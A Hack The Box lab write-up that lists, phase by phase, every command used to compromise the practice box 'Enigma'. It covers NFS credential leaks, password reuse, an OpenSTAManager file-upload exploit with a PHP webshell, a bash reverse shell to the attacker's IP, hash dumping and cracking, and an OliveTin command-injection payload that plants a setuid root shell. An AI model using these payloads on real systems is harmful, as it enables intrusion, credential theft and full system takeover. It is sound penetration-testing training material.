# Enigma HTB — Complete Command Reference

Every command we ran during the engagement, in order, with an explanation of what it does, why we ran it, and what happened (including the failures). Placeholders: `$TARGET` = box IP, `$TUN0` = your VPN IP (`10.10.16.181`), `$LPORT` = listener port (`9001`).

---

## Phase 1 — Enumeration

### Virtual host fuzzing (FAILED — but educational)

```bash
ffuf -u http://10.129.87.9/ -H "Host: FUZZ.enigma.htb" \
  -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-20000.txt
```

**What it does:** `ffuf` is a web fuzzer. `-u` is the target URL. `-H "Host: FUZZ.enigma.htb"` sends the `Host` header with `FUZZ` replaced by each line of the wordlist — this is **virtual host (vhost) fuzzing**, testing whether the server responds differently for different subdomain names all served off the same IP. `-w` is the wordlist.

**Why:** to find hidden subdomains like `admin.enigma.htb`.

**Result:** every response was the same size, so the results were noise.

---

```bash
ffuf -u http://enigma.htb/ -H "Host: FUZZ.enigma.htb" \
  -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-20000.txt -fs 154
```

**What's new:** `-fs 154` = **filter size 154**. It hides every response that's exactly 154 bytes (the "default page for a host that doesn't exist"). Only genuinely different responses survive.

**Result:** everything was 154 bytes, so this filtered out *all* results → empty. The real vhosts (`mail001`, `support_001`) simply aren't in this wordlist (numeric suffix / underscore), so brute force can't find them.

**Filter flag reference:**
- `-fs <n>` — filter by response size
- `-fw <n>` — filter by word count
- `-fl <n>` — filter by line count
- `-fc <code>` — filter by HTTP status code
- `-ac` — auto-calibrate (ffuf figures out the baseline noise itself)

---

```bash
gobuster vhost -u http://enigma.htb -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-20000.txt --append-domain
```

**What it does:** same idea as the ffuf vhost scan but with `gobuster`. `vhost` mode fuzzes the Host header; `--append-domain` appends `enigma.htb` to each wordlist entry so it tests `word.enigma.htb`.

**Result:** also empty (same reason). This confirmed vhost fuzzing was a dead-end and the foothold was elsewhere.

---

### Port scan

```bash
nmap -Pn -T4 -sC -sV -p- --min-rate 2000 10.129.87.9
```

**Flag by flag:**
- `-Pn` — skip host discovery (assume it's up; HTB blocks ping)
- `-T4` — aggressive timing (faster)
- `-sC` — run default NSE scripts
- `-sV` — service/version detection
- `-p-` — scan **all** 65535 ports
- `--min-rate 2000` — send at least 2000 packets/sec (speed)

**Result:** found 22 (SSH), 80 (HTTP/nginx), 110/995 (POP3), 111 (rpcbind), 143/993 (IMAP), 2049 (NFS), and RPC high ports. The presence of **NFS + rpcbind** was the real signpost.

---

## Phase 2 — NFS

### RPC service discovery

```bash
rpcinfo -p 10.129.87.9
```

**What it does:** queries `rpcbind` (port 111) and dumps its registration table — every RPC program, its version, protocol, and the port it's on. rpcbind is the "directory service": RPC services (like mountd, nfs) grab random high ports at startup and register with rpcbind so clients can find them.

**Result:** confirmed `mountd`, `nfs` (100003 on 2049), `status`, `nlockmgr` are live.

---

### List NFS exports

```bash
showmount -e 10.129.87.9
```

**What it does:** asks the `mountd` service (found via rpcbind) for the export list — the directories the NFS server is sharing and who's allowed.

**Result:**
```
/srv/nfs/onboarding *
```
The `*` means no client/IP restriction — anyone can mount it.

---

### Mount the share

```bash
mkdir -p /tmp/nfs
sudo mount -t nfs -o vers=3 10.129.87.9:/srv/nfs/onboarding /tmp/nfs
```

**What it does:** `mkdir` creates a local mount point. `mount -t nfs` mounts the remote export there. `-o vers=3` forces NFS protocol version 3 (v3 uses simple UID-based trust, handy for the classic privilege trick). The syntax is `IP:/remote/path  /local/path`.

**If v3 fails:** try `-o vers=4`, or drop the option.

**NFS security note (not needed here, but worth knowing):** in NFSv3 the server trusts whatever UID your client claims. If a file is owned by UID 1001 and you can't read it, create a local user with UID 1001 (or `sudo`), and the server serves it.

---

### Inspect and read the file

```bash
ls -la /tmp/nfs
find /tmp/nfs -type f 2>/dev/null
```

**What it does:** `ls -la` lists everything with permissions. `find ... -type f` recursively lists files only; `2>/dev/null` hides permission-denied noise.

**Result:** one file, `New_Employee_Access.pdf`, `-rw-r--r--` (world-readable).

```bash
cp /tmp/nfs/New_Employee_Access.pdf ~/
pdftotext ~/New_Employee_Access.pdf -
```

**What it does:** copies the PDF off the share, then `pdftotext ... -` extracts its text to stdout (the trailing `-` means "print to terminal"). `cat` on a PDF would spew binary; `pdftotext` gives readable text. (`strings file.pdf` is a cruder fallback.)

**Result — leaked creds:**
```
Username: kevin
Password: Enigma2024!
URL: http://mail001.enigma.htb
```

---

## Phase 3 — Webmail / IMAP

### Add the discovered vhost

```bash
echo "10.129.87.9  enigma.htb mail001.enigma.htb" | sudo tee -a /etc/hosts
```

**What it does:** maps the hostnames to the IP so your browser/curl can resolve `mail001.enigma.htb`. `tee -a` appends to `/etc/hosts` (needs sudo).

---

### Drive IMAP with curl (instead of the web UI)

```bash
curl -s -k --url "imaps://10.129.87.9/" --user "kevin:Enigma2024!"
```

**Flag by flag:**
- `-s` — silent (no progress bar)
- `-k` — ignore TLS cert errors (self-signed cert on the box)
- `--url "imaps://..."` — connect over IMAPS (IMAP-over-TLS, port 993)
- `--user "kevin:Enigma2024!"` — login credentials

**Result:** lists Kevin's mail folders (INBOX, Sent, Trash).

```bash
curl -s -k --url "imaps://10.129.87.9/INBOX;MAILINDEX=1" --user "kevin:Enigma2024!"
```

**What's new:** `INBOX;MAILINDEX=1` fetches message #1 from the INBOX.

**Result:** welcome email from **sarah@enigma.htb** — reveals a second user exists.

> **Rabbit-hole avoided:** Roundcube here is 1.6.16 (patched). Don't chase a Roundcube CVE — the point is the reused password.

The same password reused for Sarah gets into her mailbox, which contains:
```
Re: OpenSTAManager Access Request
URL: http://support_001.enigma.htb
Username: admin
Password: Ne3s4rtars78s
```

---

## Phase 4 — OpenSTAManager RCE (CVE-2026-38751)

### Add the third vhost

```bash
echo "10.129.87.9 support_001.enigma.htb" | sudo tee -a /etc/hosts
```

---

### Dead-end: hand-built module ZIP (FAILED)

```bash
mkdir -p /tmp/evil/shell && cd /tmp/evil
cat > shell/shell.php <<'EOF'
<?php system($_GET['cmd']); ?>
EOF
zip -r evil.zip shell/
curl "http://support_001.enigma.htb/modules/shell/shell.php?cmd=id"
```

**What it does:** builds a webshell PHP file (`system($_GET['cmd'])` runs any command passed as `?cmd=`), zips it, and tries to reach it. The `<<'EOF' ... EOF` is a **heredoc** — writes multi-line text into a file.

**Result:** 404. Two reasons:
1. No `MODULE` descriptor in the ZIP → the loader rejects it.
2. Wrong extract path — the module directory is derived from the folder name inside the ZIP.

Correct structure (from the PoC):
```
update.zip
└── run/
    ├── MODULE
    └── evil.php          -> ends up at /modules/run/evil.php
```

---

### Working exploit: clone and run the PoC

```bash
git clone https://github.com/Mkps/CVE-2026-38751-OpenSTAManager-Arbitrary-File-Upload-PoC
cd CVE-2026-38751-OpenSTAManager-Arbitrary-File-Upload-PoC
python3 cve-2026-38751.py admin Ne3s4rtars78s http://support_001.enigma.htb --lhost 10.10.16.181 --lport 9001
```

**What it does:** downloads the PoC, then runs it with positional args `username password target_url` plus `--lhost/--lport` for the reverse shell. Internally it: logs in → activates module updates → uploads a malicious ZIP module (with a valid `MODULE` descriptor + PHP payload) → tries to fire a reverse shell.

**Result:**
```
[INFO] Login successful for user admin
[INFO] Successfully activated module updates
[INFO] resp is 500                <- EXPECTED (extraction error after payload lands)
NameError: name 'count' is not defined   <- PoC BUG (harmless)
```

- `resp is 500` = the app errors after extracting the module — normal, the files already landed.
- The `NameError` crash happens **before** the reverse shell is sent, so the payload is planted but the shell never fires. Two options below.

---

### Option A: patch the PoC bug

```bash
sed -i '1i from itertools import count' cve-2026-38751.py
```

**What it does:** `sed -i` edits in place. `1i <text>` inserts `<text>` as a new line *before* line 1. This adds the missing `from itertools import count` import that caused the crash. Re-running the PoC then fires the shell itself.

---

### Option B: trigger the planted webshell manually

Listener (separate terminal):
```bash
nc -lvnp 9001
```
**Flags:** `-l` listen, `-v` verbose, `-n` no DNS resolution, `-p 9001` port.

Verify the webshell landed:
```bash
curl "http://support_001.enigma.htb/modules/run/evil.php?cmd=id"
```
**Result:** `uid=33(www-data)` = RCE confirmed. Note the correct path is `/modules/run/evil.php`.

Fire the reverse shell:
```bash
curl -G "http://support_001.enigma.htb/modules/run/evil.php" \
  --data-urlencode "cmd=bash -c 'bash -i >& /dev/tcp/10.10.16.181/9001 0>&1'"
```

**What it does:** `-G` forces a GET with the data as query params. `--data-urlencode` URL-encodes the payload (needed because of spaces/special chars). The payload `bash -i >& /dev/tcp/IP/PORT 0>&1` opens an interactive bash and redirects its input/output over a TCP socket to your listener — a classic bash reverse shell.

> **This curl hangs and eventually returns `504 Gateway Time-out` — that is SUCCESS, not failure.** The PHP request never completes because the reverse shell holds the connection open. Check your `nc` — you'll have `www-data@enigma`.

---

### Stabilize the shell

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
export TERM=xterm
```

**What it does:** spawns a pseudo-terminal (PTY) so you get a more functional shell (needed later for `su`, which refuses to run without a real terminal). `export TERM=xterm` sets the terminal type so tools like `clear`/`less` work.

Fuller version (optional):
```bash
script /dev/null -c bash
# Ctrl+Z
stty raw -echo; fg
# press Enter twice
export TERM=xterm
```

---

## Phase 5 — Lateral movement (www-data → haris)

### Recon: who exists, what's readable

```bash
ls /home
find / -name "user.txt" 2>/dev/null
cat /home/*/user.txt 2>/dev/null
```

**Result:** users `haris it kevin sarah`, but all home dirs are `Permission denied` for `www-data` → no flag yet.

---

### DB creds from the app config

> **How did we know this file was there?** Three things:
> 1. **The shell prompt gave away the app root.** The reverse shell landed in `www-data@enigma:~/html/openstamanager/modules/run$` — so we were already *inside* the app's directory tree. The app root is `~/html/openstamanager` (i.e. `/var/www/html/openstamanager`), read straight off the prompt.
> 2. **`config.inc.php` is a convention.** PHP web apps almost always store DB creds in a central config file with a predictable name (`config.php`, `config.inc.php`, `.env`, `wp-config.php`, …). OpenSTAManager's is `config.inc.php`.
> 3. **Reading web-app config for secrets is a reflex post-foothold step** — apps can't type their DB password interactively, so it's always in a file somewhere in the app.
>
> If you didn't know the filename, you'd find it by enumerating the app dir:
> ```bash
> cd ~/html/openstamanager && ls -la
> find / -name "config*.php" 2>/dev/null
> grep -rn "password" ~/html/openstamanager/ 2>/dev/null | grep -i db
> ```

```bash
cat ~/html/openstamanager/config.inc.php
```

**What it does:** reads OpenSTAManager's config file, which contains DB credentials in plaintext.

**Result:**
```php
$db_username = 'brollin';
$db_password = 'Fri3nds@9099';
$db_name = 'openstamanager';
```
> `brollin` is a **MySQL** user, not a Linux user — `su brollin` won't work.

---

### Dump user password hashes

> **How did we know the table was `zz_users`?** In the live session this value was supplied (known from the app), not discovered — a gap worth closing. Unaided, you'd enumerate the DB first:
> ```bash
> # 1. list databases (if you didn't already have the name from config)
> mysql -u brollin -p'Fri3nds@9099' -e "SHOW DATABASES;"
>
> # 2. list tables — scan for anything user/login/account-related
> mysql -u brollin -p'Fri3nds@9099' openstamanager -e "SHOW TABLES;"
>
> # 3. inspect the interesting table's columns
> mysql -u brollin -p'Fri3nds@9099' openstamanager -e "DESCRIBE zz_users;"
> ```
> Faster shortcut — query the metadata DB to find any user/password column server-wide:
> ```bash
> mysql -u brollin -p'Fri3nds@9099' -e \
> "SELECT table_schema, table_name, column_name FROM information_schema.columns WHERE column_name LIKE '%pass%' OR table_name LIKE '%user%';"
> ```
> The loop is always: **SHOW DATABASES → SHOW TABLES → DESCRIBE → SELECT.** `zz_users` stands out because of `users` (the `zz_` prefix is OpenSTAManager's convention).

```bash
mysql -u brollin -p'Fri3nds@9099' openstamanager -e "SELECT username, password FROM zz_users;"
```

**Flag by flag:** `-u` user, `-p'...'` password (no space after `-p`), then the database name, `-e` runs the SQL and exits. The query pulls the app's user table.

**Result:**
```
admin   $2y$10$rTJVUNyGGKPlhw2cFdf5AeDHVMhnIChddcHx2XxVLMQS2KsuSz4Pu
haris   $2y$10$WHf1T79sxjsZongUKT2jGeexTkvihBQyCZeoYXmObiNphrsZDr6eC
```

---

### Crack the haris hash (on Kali, not the target)

```bash
echo '$2y$10$WHf1T79sxjsZongUKT2jGeexTkvihBQyCZeoYXmObiNphrsZDr6eC' > haris.hash
hashcat -m 3200 haris.hash /usr/share/wordlists/rockyou.txt
hashcat -m 3200 haris.hash /usr/share/wordlists/rockyou.txt --show
```

**What it does:** saves the hash, then `hashcat -m 3200` (mode 3200 = **bcrypt**) cracks it against the `rockyou` wordlist. `--show` re-prints the cracked result. `$2y$` prefix = bcrypt, hence `-m 3200`.

**Result:** password = `bestfriends`.

> If rockyou is gzipped: `gunzip /usr/share/wordlists/rockyou.txt.gz` first.

---

### Switch to haris

```bash
su haris
# password: bestfriends
cat ~/user.txt
```

**What it does:** SSH is publickey-only (`Permission denied (publickey)`), so `su` (switch user) is used from the stabilized shell. `su` needs a real PTY — that's why we ran the `pty.spawn` earlier.

**Result:** `haris@enigma`, and the **user flag** (`cat ~/user.txt`).

---

## Phase 6 — Privilege escalation (haris → root via OliveTin)

> **How did we find OliveTin in the first place?** Three overlapping signals, any one of which flags it:
> 1. **Filesystem browsing** — an `olivetin` directory was visible in `www-data`'s home (`ls` in `~` showed `html  olivetin`). Wandering the filesystem after a shell is a routine habit.
> 2. **`ps aux`** — a root-owned custom binary `/usr/local/bin/OliveTin` (not a standard system daemon) stands out as a privesc candidate.
> 3. **`ss -tlnp`** — a local-only listener on `127.0.0.1:1337` (OliveTin's default port) that wasn't exposed externally.
>
> The generalizable post-foothold trio: **`ps aux`** (what runs, as whom) + **`ss -tlnp`** (what listens) + a look around home dirs / `/opt` / `/usr/local/bin`. Root-owned custom binaries and localhost-only services are the two patterns that most often lead to root. `linpeas.sh` automates exactly this.

### Recon: what runs OliveTin, and where

```bash
ps aux | grep -i olivetin
```
**Result:** `root ... /usr/local/bin/OliveTin` → **runs as root** (so its actions run as root).

```bash
ss -tlnp
ss -tlnp | grep 1337
```
**What it does:** `ss -tlnp` lists listening TCP sockets (`-t` tcp, `-l` listening, `-n` numeric ports, `-p` process). **Result:** OliveTin on `127.0.0.1:1337` (local only), plus MySQL on 3306.

```bash
find / -iname "config.yaml" 2>/dev/null | grep -i olivetin
cat /etc/OliveTin/config.yaml
```
**What it does:** locates and reads OliveTin's config, which defines the "actions" (shell commands) it exposes.

**Key config facts:**
- `authRequireGuestsToLogin: false` → **unauthenticated** users can run actions.
- The `Backup Database` action injects `{{ db_pass }}` (a `password`-typed, unsanitized argument) into a shell command → injection point.

---

### Dead-end #1: can't reach 1337 as www-data

```bash
curl -s --max-time 5 http://127.0.0.1:1337/ ; echo "---done---"
timeout 5 bash -c 'echo > /dev/tcp/127.0.0.1/1337' && echo OPEN || echo BLOCKED
```

**What it does:** first curl tests the API (with a short timeout so it fails fast). The second uses bash's built-in `/dev/tcp` to test the port with no curl involved. `timeout 5` kills it after 5s.

**Result:** `BLOCKED` — connection **timed out** (not refused). Since the port is clearly listening, a timeout on loopback = a host firewall filtering by user. **www-data is blocked; you must be haris.**

Ruled out "am I in a container?":
```bash
cat /proc/1/cgroup          # 0::/init.scope  -> host, not docker
ls -la /.dockerenv 2>/dev/null
hostname                    # enigma
id                          # uid=33(www-data)
ip addr                     # real eth0 with box IP
```

---

### Dead-end #2: wrong action and wrong JSON field

Early attempts targeted the `ping_host` action with an `actionId` field:

```bash
curl -s -X POST http://127.0.0.1:1337/api/StartAction \
  -H "Content-Type: application/json" \
  -d '{"actionId":"ping_host","arguments":{"host":"; chmod +s /bin/bash;","count":"1"}}'
```

**Why it failed:**
- `ping_host`'s `host` arg is `ascii_identifier`-typed → strips `;` and spaces, killing the injection.
- Wrong API path and wrong field name (`actionId`) → server read the ID as blank: `{"code":"not_found","message":"action with ID  not found"}`.

---

### Enumerate the real API (as haris)

> **How did we find this endpoint path?** In the live session it was supplied from prior knowledge of OliveTin — the short `/api/StartAction` guess failed and we switched to the full ConnectRPC path. Unaided, you'd find it by:
> 1. **Reading the web UI's JavaScript** — the frontend has to name every API path it calls, so grep it:
>    ```bash
>    curl -s http://127.0.0.1:1337/ | grep -Eo 'src="[^"]+"'          # find JS bundles
>    curl -s http://127.0.0.1:1337/<bundle>.js | grep -Eo '/api/[A-Za-z0-9./]+'
>    ```
> 2. **Browser DevTools → Network tab** — port-forward 1337 out (`ssh -L 1337:127.0.0.1:1337 ...`), click a button in the UI, and copy the exact path + JSON body the UI sends.
> 3. **Grepping the binary / docs** — OliveTin is open source; `strings /usr/local/bin/OliveTin | grep -i 'OliveTinApiService\|/api/'` dumps the RPC method names.
>
> The path shape `/api/<package>.<version>.<Service>/<Method>` is the standard **ConnectRPC / gRPC-web** format — recognizing it makes the pieces predictable. That's also why the short `/api/StartAction` guess failed: the gateway routes on the full qualified name.

```bash
curl -s http://127.0.0.1:1337/api/olivetin.api.v1.OliveTinApiService/GetDashboard \
  -H 'Content-Type: application/json' --data '{}'
```

**What it does:** the correct endpoint is the **ConnectRPC gateway** path `/api/olivetin.api.v1.OliveTinApiService/GetDashboard`. It returns the full dashboard JSON listing every action and its `bindingId` (the real internal ID). POST with an empty body `{}`.

**Result:** most actions have random UUID bindingIds, but `Backup Database` keeps `bindingId: backup_database` (because its config had an explicit `id:`).

Isolate it:
```bash
curl -s http://127.0.0.1:1337/api/olivetin.api.v1.OliveTinApiService/GetDashboard \
  -H 'Content-Type: application/json' --data '{}' | tr ',' '\n' | grep -B1 'Backup Database'
```
**What it does:** `tr ',' '\n'` splits the JSON onto separate lines; `grep -B1` shows the matching line plus the one before it (the bindingId sits just above the title).

---

### Isolating the field-name bug

The ID was right but requests still failed. Test with a trivial known-good action to isolate value-vs-format:

```bash
# actionId -> FAILS (blank ID)
curl -s -X POST -H 'Content-Type: application/json' -d '{"actionId":"date"}' \
  http://127.0.0.1:1337/api/olivetin.api.v1.OliveTinApiService/StartAction
# {"code":"not_found","message":"action with ID  not found"}

# bindingId -> WORKS
curl -s -X POST -H 'Content-Type: application/json' -d '{"bindingId":"date"}' \
  http://127.0.0.1:1337/api/olivetin.api.v1.OliveTinApiService/StartAction
# {"executionTrackingId":"..."}
```

**Conclusion:** the correct field is **`bindingId`**, not `actionId`.

> **Reusable lesson:** when an API says "ID not found" but the ID definitely exists, test the request *shape* with a trivial known-good value to find out whether it's the value or the format that's wrong.

---

### Build the injection payload (paste-safe method)

```bash
cat > /tmp/p.json << 'EOF'
{"bindingId":"backup_database","arguments":[{"name":"db_user","value":"backup_svc"},{"name":"db_pass","value":"x' ; install -m 4755 /bin/bash /tmp/.bs ; #"},{"name":"db_name","value":"production"}]}
EOF
cat /tmp/p.json
```

**What it does:** writes the request body to a file (heredoc), then `cat`s it to confirm it's intact. Writing to a file avoids **bracketed-paste mangling** — in a raw reverse shell, pasting a long line full of quotes gets corrupted; a file sidesteps that entirely.

**How the `db_pass` value injects** against the action's `mysqldump -u ... -p'{{ db_pass }}' ...`:
- `x'` — closes the single quote wrapping the password.
- `; install -m 4755 /bin/bash /tmp/.bs ;` — runs as its own command, as root. `install -m 4755` copies `/bin/bash` to `/tmp/.bs` with mode `4755` = the **setuid bit** (`4`) + `rwxr-xr-x`. A setuid-root binary runs with root's privileges.
- `#` — comments out the rest of the original command line so nothing errors.

---

### Fire it

```bash
curl -s -X POST -H 'Content-Type: application/json' --data @/tmp/p.json \
  http://127.0.0.1:1337/api/olivetin.api.v1.OliveTinApiService/StartAction
```

**Flag by flag:** `-X POST` (method), `-H` (JSON content type), `--data @/tmp/p.json` (send the file's contents as the body).

**Result:** `{"executionTrackingId":"8cec4cc1-..."}` = the action ran successfully as root, and the injected `install` command executed.

---

### Become root

```bash
ls -la /tmp/.bs
```
**Result:** `-rwsr-xr-x 1 root root ... /tmp/.bs` — the `s` in `rws` confirms the setuid bit is set and it's owned by root.

```bash
/tmp/.bs -p
id
cat /root/root.txt
```

**What it does:** runs the setuid bash with **`-p`** (privileged mode). Without `-p`, bash drops its effective UID back to the real user (haris) on startup; `-p` keeps `euid=0`, giving a root shell.

**Result:**
```
uid=1000(haris) gid=1000(haris) euid=0(root) ...
```
`euid=0(root)` = root. `cat /root/root.txt` = **root flag**. (Watch the space: `cat /root/root.txt`, not `cat/root/root.txt`.)

---

## Appendix A — Handling box resets

The IP changed twice. On reset, only the *shell* is gone — all creds/passwords are static. Quick re-entry:

```bash
# fix /etc/hosts
sudo sed -i '/enigma.htb/d' /etc/hosts
echo "<NEW_IP>  enigma.htb mail001.enigma.htb support_001.enigma.htb" | sudo tee -a /etc/hosts

# re-plant + catch shell
nc -lvnp 9001    # terminal 1
python3 cve-2026-38751.py admin Ne3s4rtars78s http://support_001.enigma.htb --lhost 10.10.16.181 --lport 9001   # terminal 2
curl "http://support_001.enigma.htb/modules/run/evil.php?cmd=id"   # confirm webshell
curl -G "http://support_001.enigma.htb/modules/run/evil.php" --data-urlencode "cmd=bash -c 'bash -i >& /dev/tcp/10.10.16.181/9001 0>&1'"

# straight to haris (creds unchanged)
python3 -c 'import pty;pty.spawn("/bin/bash")'
export TERM=xterm
su haris          # bestfriends

# straight to root
cat > /tmp/p.json << 'EOF'
{"bindingId":"backup_database","arguments":[{"name":"db_user","value":"backup_svc"},{"name":"db_pass","value":"x' ; install -m 4755 /bin/bash /tmp/.bs ; #"},{"name":"db_name","value":"production"}]}
EOF
curl -s -X POST -H 'Content-Type: application/json' --data @/tmp/p.json http://127.0.0.1:1337/api/olivetin.api.v1.OliveTinApiService/StartAction
/tmp/.bs -p
cat /root/root.txt
```

---

## Appendix B — Credential / value cheat sheet

| Item | Value |
|------|-------|
| Kevin webmail | `kevin : Enigma2024!` |
| Sarah webmail | `sarah : Enigma2024!` (reused) |
| OpenSTAManager admin | `admin : Ne3s4rtars78s` |
| MySQL (from config.inc.php) | `brollin : Fri3nds@9099` |
| haris (cracked bcrypt) | `haris : bestfriends` |
| OliveTin action bindingId | `backup_database` |
| OliveTin injection field | `db_pass` (unsanitized, `password` type) |
| OliveTin API endpoint | `/api/olivetin.api.v1.OliveTinApiService/StartAction` |
| OliveTin JSON id field | `bindingId` (NOT `actionId`) |

---

## Appendix C — Gotchas that cost time

1. **Vhost fuzzing was a dead-end** — `mail001`/`support_001` aren't in wordlists; they're leaked via NFS.
2. **Roundcube 1.6.16 is patched** — chasing its CVEs is a rabbit hole; the value is the reused password.
3. **Manual module ZIP failed** — needs a `MODULE` descriptor; shell lands at `/modules/run/evil.php`.
4. **PoC `resp is 500` + `NameError` are harmless** — the payload lands; trigger the shell manually or patch the import.
5. **Reverse-shell trigger returns 504** — that's success (connection held open), not failure.
6. **1337 blocked for www-data** — host firewall by uid; you must be `haris`.
7. **API field is `bindingId`, not `actionId`** — isolate with a trivial known-good action (`date`).
8. **Raw-shell paste mangling** — write payloads to a file with a heredoc, send with `--data @file`.
9. **SUID bash needs `-p`** — otherwise it drops back to the calling user.
